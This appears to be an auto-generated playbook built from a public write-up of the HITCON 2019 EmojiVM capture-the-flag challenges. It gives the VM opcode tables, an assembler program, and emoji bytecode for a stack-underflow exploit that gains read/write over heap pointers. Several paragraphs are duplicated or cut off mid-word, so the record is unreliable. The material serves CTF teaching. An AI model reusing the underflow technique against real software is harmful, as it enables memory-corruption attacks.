# EmojiVM/EmojiiVM/EmojiiiVM

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9BFCEBA957367502`
> Repository: pwning/public-writeup
> Original path: hitcon2019/emojivm/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/emojivm/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Hitcon 2019
**Difficulty:** 

## Description

In the first challenge, we need to reverse engineer a program written in EmojiVM. We're given the VM emulator and a program written in it. The VM simply translates each codepoint in the bytecode (UTF-8 encoded emoji) into a small number based on two different tables. Table 1, the opcode table, translates certain emoji into the numbers 1-23. Table 2, the data table, translates certain other emoji into the numbers 0-10, and is only used with a particular opcode. Reversing the VM, we worked out what each emoji opcode did, and gave them names: The "g" functions work with a set of ten "global" arrays of bytes which can be freely allocated, written and indexed. Otherwise, every operation works on the stack - there are only two registers, the stack pointer and instruction pointer. The "push" instruction is followed by one of the following 11 "data" emoji with the corresponding value, pushing th

## Concept

In the first challenge, we need to reverse engineer a program written in EmojiVM. We're given the VM emulator and a program written in it. The VM simply translates each codepoint in the bytecode (UTF-8 encoded emoji) into a small number based on two different tables. Table 1, the opcode table, translates certain emoji into the numbers 1-23. Table 2, the data table, translates certain other emoji into the numbers 0-10, and is only used with a particular opcode. Reversing the VM, we worked out what each emoji opcode did, and gave them names: The "g" functions work with a set of ten "global" arrays of bytes which can be freely allocated, written and indexed. Otherwise, every operation works on the stack - there are only two registers, the stack pointer and instruction pointer. The "push" instruction is followed by one of the following 11 "data" emoji with the corresponding value, pushing th

## Objective

Reproduce the documented solution for EmojiVM/EmojiiVM/EmojiiiVM and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- EmojiVM - reverse challenge - 77 solves (187 points)
- EmojiVM - reverse challenge - 77 solves (187 points) (command 2)
- EmojiiVM - misc challenge - 66 solves (198 points)
- EmojiiiVM - pwning challenge - 39 solves (236 points)

## Tools

python

## Phases

### exploitation: EmojiVM - reverse challenge - 77 solves (187 points)

In the first challenge, we need to reverse engineer a program written in EmojiVM. We're given the VM emulator and a program written in it. The VM simply translates each codepoint in the bytecode (UTF-8 encoded emoji) into a small number based on two different tables. Table 1, the opcode table, translates certain emoji into the numbers 1-23. Table 2, the data table, translates certain other emoji into the numbers 0-10, and is only used with a particular opcode. Reversing the VM, we worked out wha

Documented artifact:
🈳 nop
➕ add
➖ sub
❌ mul
❓ mod
❎ xor
👫 and
💀 lt
💯 eq
🚀 jmp
🈶 jnz
🈚 jz
⏬ push
🔝 pop
📤 gget
📥 gset
🆕 galloc
🆓 gfree
📄 gread
📝 gwrite
🔡 dumpstack
🔢 printint
🛑 halt

### exploitation: EmojiVM - reverse challenge - 77 solves (187 points) (command 2)

In the first challenge, we need to reverse engineer a program written in EmojiVM. We're given the VM emulator and a program written in it. The VM simply translates each codepoint in the bytecode (UTF-8 encoded emoji) into a small number based on two different tables. Table 1, the opcode table, translates certain emoji into the numbers 1-23. Table 2, the data table, translates certain other emoji into the numbers 0-10, and is only used with a particular opcode. Reversing the VM, we worked out wha

Documented artifact:
😀 0
😁 1
😂 2
🤣 3
😜 4
😄 5
😅 6
😆 7
😉 8
😊 9
😍 10

### exploitation: EmojiiVM - misc challenge - 66 solves (198 points)

All we have to do here is write a program, less than 2000 bytes, which outputs a 9x9 multiplication table. To achieve that, we wrote a macro assembler based on our disas.py output, which uses the C preprocessor and some simple label logic. With this assembler, it was just a matter of writing two nested loops. This is the assembly code: and the final EmojiVM program (585 bytes): When sent to the remote server, we get the nice flag: <REDACTED_FLAG>

Documented artifact:
#define SET(x) push x; push 0; gset
#define GET(x) push x; push 0; gget

push 2
galloc

push 1; SET(0)
outer:
  push 1; SET(1)
  inner:
    GET(0); printint
    push 32; push 42; push 32; dumpstack
    GET(1); printint
    push 32; push 61; push 32; dumpstack
    GET(0); GET(1); mul; printint
    push 10; dumpstack
  GET(1); push 1; add; SET(1)
  GET(1); push 10; eq; jz inner

GET(0); push 1; add; SET(0)
GET(0); push 10; eq; jz outer

halt

**Expected:** ⏬😂🆕⏬😁⏬😀⏬😀📥⏬😁⏬😁⏬😀📥⏬😀⏬😀📤🔢⏬🤣⏬😍❌⏬😂➕⏬😜⏬😍❌⏬😂➕⏬🤣⏬😍❌⏬😂➕🔡⏬😁⏬😀📤🔢⏬🤣⏬😍❌⏬😂➕⏬😅⏬😍❌⏬😁➕⏬🤣⏬😍❌⏬😂➕🔡⏬😀⏬😀📤⏬😁⏬😀📤❌🔢⏬😍🔡⏬😁⏬😀📤⏬😁➕⏬😁⏬😀📥⏬😁⏬😀📤⏬😍💯⏬😀⏬😍❌⏬😁➕⏬😍❌⏬😆➕🈚⏬😀⏬😀📤⏬😁➕⏬😀⏬😀📥⏬😀⏬😀📤⏬😍💯⏬😀⏬😍❌⏬😀➕⏬😍❌⏬😍➕🈚🛑

### exploitation: EmojiiiVM - pwning challenge - 39 solves (236 points)

I spotted the bug while reversing the VM - almost none of the opcodes actually check to see if the stack is empty before popping it, so we can underflow the stack. Right under the stack is the array of 10 global array pointers, meaning that if we underflow to there we can start messing with those pointers (leaking them to get addresses and then modifying them to get read/what/where). Our exploit is very simple. Each array pointer points to a header chunk allocated in the heap, which points to th

**Expected:** ⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕⏬😁⏬😍❌⏬😅➕🆕➕🔝🔝🔝🔝⏬🤣⏬😍❌⏬😂➕⏬😀➖➕🔝🔢🔝🔝🔝🔝⏬😀⏬😍🔡🔝⏬😄📄⏬😜📄⏬😀⏬😜📤⏬😀💯⏬😁⏬😍❌⏬😉➕⏬😍❌⏬😍➕🈶⏬😀⏬😜📤⏬😁💯⏬😁⏬😍❌⏬😍➕⏬😍❌⏬😄➕🈶⏬😀⏬😜📤⏬😂💯⏬😂⏬😍❌⏬😂➕⏬😍❌⏬🤣➕🈶⏬😀⏬😜📤⏬🤣💯⏬😂⏬😍❌⏬😜➕⏬😍❌⏬😁➕🈶⏬😁⏬😍❌⏬😉➕⏬😍❌⏬😍➕🚀⏬😅📝⏬😀⏬😍❌⏬😊➕⏬😍❌⏬😂➕🚀⏬😅📄⏬😀⏬😍❌⏬😊➕⏬😍❌⏬😂➕🚀⏬😅🆓🛑

## Source

- Repository: `pwning/public-writeup`
- Path: `hitcon2019/emojivm/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/hitcon2019/emojivm/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
